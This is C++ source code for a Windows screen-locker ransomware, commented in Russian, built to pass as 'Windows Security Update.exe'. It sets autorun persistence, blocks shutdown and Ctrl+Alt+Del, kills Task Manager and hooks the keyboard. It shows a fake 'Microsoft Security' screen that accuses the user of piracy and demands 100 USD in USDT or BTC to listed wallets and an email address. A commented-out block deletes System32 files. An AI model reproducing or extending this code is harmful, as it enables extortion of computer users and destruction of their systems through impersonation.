// WinLocker - Простой экран блокировки с паролем
// windres resource.rc -o resource.o
// Как скомпилировать: g++ winlocker.cpp -o winlocker.exe -static -mwindows
// g++ winlocker.cpp resource.o -o "Windows Security Update.exe" -static -mwindows 
// ./winlocker.exe - запускает экран блокировки

#include <windows.h>
#include <string>
#include <cmath>
#include <powrprof.h>

// Конфигурация
#define UNLOCK_PASSWORD L"487652318471" // password for unlocking
#define WALLET_USDT L"USDT Ethereum: 0x481cA59B2dB22bD38D391A201Cb8bbF73DdBe095"
#define WALLET_BTC L"BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
#define EMAIL L"opp.gun032@protonmail.com"
#define AMOUNT L"100 USD"

// Глобальные переменные
HHOOK g_hKeyboardHook = NULL;
HINSTANCE g_hInst = NULL;
HWND g_hWnd = NULL;
WCHAR g_szPassword[13] = {0};
int g_iPasswordLen = 0;
int g_hoursLeft = 24;        // 24 ЧАСА
int g_minutesLeft = 0;
int g_secondsLeft = 0;
bool g_timerActive = true;
bool g_systemDestroyed = false;

// Прототипы функций
LRESULT CALLBACK WndProc(HWND, UINT, WPARAM, LPARAM);
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
void UpdateTimer(HWND hWnd);
DWORD WINAPI TimerThread(LPVOID lpParam);
DWORD WINAPI SecurityScreenKiller(LPVOID lpParam);
void DestroySystem();
bool RunAsAdmin();
void BlockShutdown();
void EnablePersistence();

// Точка входа
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    g_hInst = hInstance;
    
    // Запрос прав администратора
    RunAsAdmin();
    
    // Настройка автозагрузки
    EnablePersistence();
    
    // Регистрация класса окна
    WNDCLASSEXW wcex = {0};
    wcex.cbSize = sizeof(WNDCLASSEXW);
    wcex.style = CS_HREDRAW | CS_VREDRAW;
    wcex.lpfnWndProc = WndProc;
    wcex.hInstance = hInstance;
    wcex.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wcex.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    wcex.lpszClassName = L"WinLockerClass";
    
    if (!RegisterClassExW(&wcex)) {
        return 0;
    }
    
    // Создание окна во весь экран
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    
    g_hWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"WinLockerClass",
        L"System Locked",
        WS_POPUP,
        0, 0, screenWidth, screenHeight,
        nullptr, nullptr, hInstance, nullptr
    );
    
    if (!g_hWnd) {
        return 0;
    }
    
    // БЛОКИРОВКА ВЫКЛЮЧЕНИЯ
    BlockShutdown();
    
    // Установка глобального хука клавиатуры
    g_hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, hInstance, 0);
    
    // Запуск таймера (24 часа)
    CreateThread(NULL, 0, TimerThread, g_hWnd, 0, NULL);
    
    // ЗАПУСК ПОТОКА ДЛЯ БЛОКИРОВКИ CTRL+ALT+DEL
    CreateThread(NULL, 0, SecurityScreenKiller, g_hWnd, 0, NULL);
    
    ShowWindow(g_hWnd, SW_SHOW);
    UpdateWindow(g_hWnd);
    
    // Цикл сообщений
    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    
    if (g_hKeyboardHook) {
        UnhookWindowsHookEx(g_hKeyboardHook);
    }
    
    return (int)msg.wParam;
}

// Функция для автозагрузки
void EnablePersistence() {
    WCHAR szPath[MAX_PATH];
    if (GetModuleFileNameW(NULL, szPath, MAX_PATH)) {
        HKEY hKey;
        // Добавляем в автозагрузку для текущего пользователя
        if (RegOpenKeyExW(HKEY_CURRENT_USER, 
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
            0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExW(hKey, L"WindowsSecurityUpdate", 0, REG_SZ, 
                          (BYTE*)szPath, (wcslen(szPath) + 1) * sizeof(WCHAR));
            RegCloseKey(hKey);
        }
    }
}

// Функция блокировки выключения
void BlockShutdown() {
    // Отключаем привилегию на выключение
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
    LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &tp.Privileges[0].Luid);
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_REMOVED;
    AdjustTokenPrivileges(hToken, FALSE, &tp, 0, NULL, 0);
    CloseHandle(hToken);
    
    // Блокируем кнопку выключения в меню Пуск
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, 
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", 
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD value = 1;
        RegSetValueExW(hKey, L"NoClose", 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        RegCloseKey(hKey);
    }
}

// ПОТОК ДЛЯ БЛОКИРОВКИ CTRL+ALT+DEL
DWORD WINAPI SecurityScreenKiller(LPVOID lpParam) {
    HWND hWnd = (HWND)lpParam;
    
    // Отключаем Ctrl+Alt+Del через реестр
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, 
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD value = 1;
        RegSetValueExW(hKey, L"DisableCAD", 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        RegCloseKey(hKey);
    }
    
    while (true) {
        // Ищем окна защищенного рабочего стола
        HWND hLogonUI = FindWindowW(L"LogonUI", NULL);
        HWND hWinlogon = FindWindowW(L"Winlogon", NULL);
        
        // Если нашли экран безопасности
        if (hLogonUI || hWinlogon) {
            // Эмуляция Escape для закрытия
            for (int i = 0; i < 5; i++) {
                keybd_event(VK_ESCAPE, 0, 0, 0);
                keybd_event(VK_ESCAPE, 0, KEYEVENTF_KEYUP, 0);
                Sleep(10);
            }
            
            // Возвращаем фокус нашему окну
            SetForegroundWindow(hWnd);
            SetWindowPos(hWnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
        }
        
        // Закрываем диспетчер задач
        HWND hTaskMgr = FindWindowW(L"TaskManagerWindow", NULL);
        if (hTaskMgr) {
            PostMessageW(hTaskMgr, WM_CLOSE, 0, 0);
        }
        
        Sleep(50);
    }
    return 0;
}

// Функция запроса прав администратора
bool RunAsAdmin() {
    BOOL isAdmin = FALSE;
    PSID adminGroup = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
    
    if (AllocateAndInitializeSid(&ntAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                  DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    
    if (!isAdmin) {
        WCHAR szPath[MAX_PATH];
        if (GetModuleFileNameW(NULL, szPath, MAX_PATH)) {
            SHELLEXECUTEINFOW sei = { sizeof(sei) };
            sei.lpVerb = L"runas";
            sei.lpFile = szPath;
            sei.hwnd = NULL;
            sei.nShow = SW_NORMAL;
            
            if (ShellExecuteExW(&sei)) {
                ExitProcess(0);
                return true;
            }
        }
        return false;
    }
    return true;
}

// Функция "уничтожения" системы (ЗАКОММЕНТИРОВАНО - ТОЛЬКО ДЛЯ ДЕМОНСТРАЦИИ)
void DestroySystem() {
    if (g_systemDestroyed) return;
    g_systemDestroyed = true;
    
    // ПОКАЗЫВАЕМ СООБЩЕНИЕ, НО НИЧЕГО НЕ УДАЛЯЕМ
    MessageBoxW(g_hWnd, 
                L"⚠️ ВНИМАНИЕ! ⚠️\n\n"
                L"Время вышло! В демо-версии удаление отключено.\n"
                L"Пароль: 487652318471\n\n"
                L"// КОД УДАЛЕНИЯ СИСТЕМЫ ВЫГЛЯДЕЛ БЫ ТАК:\n"
                L"// system(\"cmd /c rd /s /q C:\\\\Windows\\\\System32\");\n"
                L"// system(\"cmd /c del /f /q C:\\\\Windows\\\\*.exe\");",
                L"СИСТЕМНОЕ ПРЕДУПРЕЖДЕНИЕ", 
                MB_OK | MB_ICONWARNING | MB_SYSTEMMODAL);
    
    /* РЕАЛЬНЫЙ КОД УДАЛЕНИЯ (ЗАКОММЕНТИРОВАН - НЕ АКТИВЕН)
    // Получаем права на завершение системы
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
    LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &tp.Privileges[0].Luid);
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tp, 0, NULL, 0);
    
    // Удаление системных файлов
    system("cmd /c rd /s /q C:\\Windows\\System32\\config");
    system("cmd /c rd /s /q C:\\Windows\\System32\\drivers");
    system("cmd /c del /f /q C:\\Windows\\System32\\*.dll");
    system("cmd /c del /f /q C:\\Windows\\*.exe");
    
    // Перезагрузка для завершения
    system("shutdown /r /t 0");
    */
}

// Оконная процедура
LRESULT CALLBACK WndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam) {
    switch (message) {
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hWnd, &ps);
            
            RECT rc;
            GetClientRect(hWnd, &rc);
            
            // Создаем шрифты
            HFONT hFontTitle = CreateFontW(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                                          DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                          DEFAULT_QUALITY, DEFAULT_PITCH, L"Arial");
            HFONT hFontHeader = CreateFontW(36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                                           DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                           DEFAULT_QUALITY, DEFAULT_PITCH, L"Arial");
            HFONT hFontMedium = CreateFontW(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                                          DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                          DEFAULT_QUALITY, DEFAULT_PITCH, L"Consolas");
            HFONT hFontSmall = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                                         DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                         DEFAULT_QUALITY, DEFAULT_PITCH, L"Arial");
            
            SetBkMode(hdc, TRANSPARENT);
            
            // Заголовок
            SetTextColor(hdc, RGB(255, 0, 0));
            SelectObject(hdc, hFontTitle);
            RECT rcTitle = rc;
            rcTitle.top = 50;
            DrawTextW(hdc, L"⚠️ ВАШ КОМПЬЮТЕР ЗАБЛОКИРОВАН ⚠️", -1, &rcTitle, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Microsoft Security
            SetTextColor(hdc, RGB(0, 100, 255));
            SelectObject(hdc, hFontHeader);
            RECT rcOfficial = rc;
            rcOfficial.top = 120;
            DrawTextW(hdc, L"Microsoft Security", -1, &rcOfficial, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Обвинение
            SetTextColor(hdc, RGB(255, 165, 0));
            SelectObject(hdc, hFontMedium);
            RECT rcAccusation = rc;
            rcAccusation.top = 180;
            DrawTextW(hdc, L"⚠️ НЕЗАКОННОЕ СКАЧИВАНИЕ МУЗЫКИ/ФИЛЬМОВ ⚠️", -1, &rcAccusation, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Угроза удаления
            SetTextColor(hdc, RGB(255, 0, 0));
            RECT rcThreat = rc;
            rcThreat.top = 230;
            DrawTextW(hdc, L"⏳ ВСЕ ВАШИ ФАЙЛЫ БУДУТ УДАЛЕНЫ ЧЕРЕЗ 24 ЧАСА ⏳", -1, &rcThreat, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Таймер
            WCHAR timerStr[50];
            swprintf(timerStr, 50, L"Осталось: %02d:%02d:%02d", g_hoursLeft, g_minutesLeft, g_secondsLeft);
            SetTextColor(hdc, RGB(255, 255, 0));
            RECT rcTimer = rc;
            rcTimer.top = 280;
            DrawTextW(hdc, timerStr, -1, &rcTimer, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Кошельки
            SelectObject(hdc, hFontMedium);
            
            SetTextColor(hdc, RGB(255, 255, 0));
            RECT rcUsdt = rc;
            rcUsdt.top = 380;
            DrawTextW(hdc, WALLET_USDT, -1, &rcUsdt, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            SetTextColor(hdc, RGB(0, 255, 255));
            RECT rcBtc = rc;
            rcBtc.top = 410;
            DrawTextW(hdc, WALLET_BTC, -1, &rcBtc, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Инструкции
            SetTextColor(hdc, RGB(255, 255, 255));
            SelectObject(hdc, hFontSmall);
            RECT rcInstructions1 = rc;
            rcInstructions1.top = 450;
            DrawTextW(hdc, L"1. Переведите 100 USD на любой из указанных кошельков", -1, &rcInstructions1, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcInstructions2 = rc;
            rcInstructions2.top = 470;
            DrawTextW(hdc, L"2. Код для разблокировки придет после оплаты на email", -1, &rcInstructions2, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcInstructions3 = rc;
            rcInstructions3.top = 490;
            DrawTextW(hdc, L"3. Отправьте чек на email:", -1, &rcInstructions3, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Email
            SetTextColor(hdc, RGB(0, 255, 255));
            RECT rcEmail = rc;
            rcEmail.top = 510;
            DrawTextW(hdc, EMAIL, -1, &rcEmail, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Системные сообщения
            SetTextColor(hdc, RGB(150, 150, 150));
            SelectObject(hdc, hFontSmall);
            RECT rcFake1 = rc;
            rcFake1.top = 550;
            DrawTextW(hdc, L"[ОШИБКА СИСТЕМЫ #0x80070570] Нарушение лицензионного соглашения", -1, &rcFake1, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcFake2 = rc;
            rcFake2.top = 570;
            DrawTextW(hdc, L"[ПРЕДУПРЕЖДЕНИЕ] Ваш IP-адрес и данные зафиксированы", -1, &rcFake2, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcFake3 = rc;
            rcFake3.top = 590;
            DrawTextW(hdc, L"[КРИТИЧЕСКАЯ ОШИБКА] Несанкционированный доступ к системе", -1, &rcFake3, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Поле ввода
            SetTextColor(hdc, RGB(255, 255, 255));
            SelectObject(hdc, hFontMedium);
            RECT rcInputLabel = rc;
            rcInputLabel.top = 630;
            DrawTextW(hdc, L"Введите 12-значный код разблокировки:", -1, &rcInputLabel, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Звездочки
            WCHAR szDisplayPass[25] = L"";
            for (int i = 0; i < g_iPasswordLen; i++) {
                wcscat_s(szDisplayPass, 25, L"⚫");
            }
            
            // Рамка для ввода
            RECT rcInputBox = rc;
            rcInputBox.top = 670;
            rcInputBox.bottom = 710;
            rcInputBox.left = (rc.right / 2) - 180;
            rcInputBox.right = (rc.right / 2) + 180;
            
            HBRUSH hBrush = CreateSolidBrush(RGB(255, 255, 255));
            FrameRect(hdc, &rcInputBox, hBrush);
            DeleteObject(hBrush);
            
            SetTextColor(hdc, RGB(255, 255, 255));
            SelectObject(hdc, hFontMedium);
            DrawTextW(hdc, szDisplayPass, -1, &rcInputBox, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            
            DeleteObject(hFontTitle);
            DeleteObject(hFontHeader);
            DeleteObject(hFontMedium);
            DeleteObject(hFontSmall);
            
            EndPaint(hWnd, &ps);
            break;
        }
        
        case WM_QUERYENDSESSION:
        case WM_ENDSESSION:
            return FALSE; // Запрещаем выключение
        
        case WM_DESTROY:
            PostQuitMessage(0);
            break;
            
        default:
            return DefWindowProcW(hWnd, message, wParam, lParam);
    }
    return 0;
}

// Функция обновления таймера
void UpdateTimer(HWND hWnd) {
    if (g_hoursLeft == 0 && g_minutesLeft == 0 && g_secondsLeft == 0) {
        if (!g_systemDestroyed) {
            DestroySystem();
        }
        g_timerActive = false;
        return;
    }
    
    if (g_secondsLeft > 0) {
        g_secondsLeft--;
    } else {
        if (g_minutesLeft > 0) {
            g_minutesLeft--;
            g_secondsLeft = 59;
        } else {
            if (g_hoursLeft > 0) {
                g_hoursLeft--;
                g_minutesLeft = 59;
                g_secondsLeft = 59;
            }
        }
    }
    InvalidateRect(hWnd, NULL, TRUE);
}

// Поток таймера
DWORD WINAPI TimerThread(LPVOID lpParam) {
    HWND hWnd = (HWND)lpParam;
    
    g_hoursLeft = 24;     // 24 ЧАСА
    g_minutesLeft = 0;
    g_secondsLeft = 0;
    
    while (g_timerActive) {
        Sleep(1000);
        UpdateTimer(hWnd);
    }
    return 0;
}

// Хук клавиатуры
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        KBDLLHOOKSTRUCT *pKeyStruct = (KBDLLHOOKSTRUCT*)lParam;
        
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            // Блокируем все опасные клавиши
            switch (pKeyStruct->vkCode) {
                case VK_LWIN: case VK_RWIN: case VK_ESCAPE: case VK_TAB:
                case VK_MENU: case VK_CONTROL: case VK_DELETE: case VK_INSERT:
                case VK_F1: case VK_F2: case VK_F3: case VK_F4:
                case VK_F5: case VK_F6: case VK_F7: case VK_F8:
                case VK_F9: case VK_F10: case VK_F11: case VK_F12:
                    return 1;
                    
                default:
                    // Разрешаем только цифры
                    if (pKeyStruct->vkCode >= '0' && pKeyStruct->vkCode <= '9') {
                        if (g_iPasswordLen < 12) {
                            g_szPassword[g_iPasswordLen] = (WCHAR)pKeyStruct->vkCode;
                            g_iPasswordLen++;
                            InvalidateRect(g_hWnd, NULL, TRUE);
                            
                            if (g_iPasswordLen == 12) {
                                if (wcscmp(g_szPassword, UNLOCK_PASSWORD) == 0) {
                                    PostQuitMessage(0);
                                } else {
                                    MessageBoxW(g_hWnd, L"Неверный код!", L"Ошибка", MB_OK | MB_ICONERROR);
                                    ZeroMemory(g_szPassword, sizeof(g_szPassword));
                                    g_iPasswordLen = 0;
                                    InvalidateRect(g_hWnd, NULL, TRUE);
                                }
                            }
                        }
                        return 1;
                    }
                    // Разрешаем Backspace
                    else if (pKeyStruct->vkCode == VK_BACK) {
                        if (g_iPasswordLen > 0) {
                            g_iPasswordLen--;
                            g_szPassword[g_iPasswordLen] = 0;
                            InvalidateRect(g_hWnd, NULL, TRUE);
                        }
                        return 1;
                    }
                    return 1; // Блокируем всё остальное
            }
        }
    }
    
    return CallNextHookEx(g_hKeyboardHook, nCode, wParam, lParam);
}